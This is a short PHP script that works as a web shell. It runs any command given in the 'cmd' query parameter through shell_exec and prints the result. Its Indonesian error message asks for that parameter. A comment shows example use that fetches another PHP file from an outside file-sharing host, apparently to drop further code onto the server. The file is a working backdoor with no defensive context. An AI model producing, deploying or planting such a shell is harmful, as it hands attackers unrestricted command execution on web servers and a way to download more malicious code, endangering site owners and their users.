<?php
// script.php?cmd=curl%20-O%20https://bashupload.com/QeczU/aw.php

if (!isset($_GET['cmd'])) {
    exit('Parameter ?cmd= diperlukan.');
}

$cmd = $_GET['cmd'];
$output = shell_exec($cmd);

echo "<pre>" . htmlspecialchars($output) . "</pre>";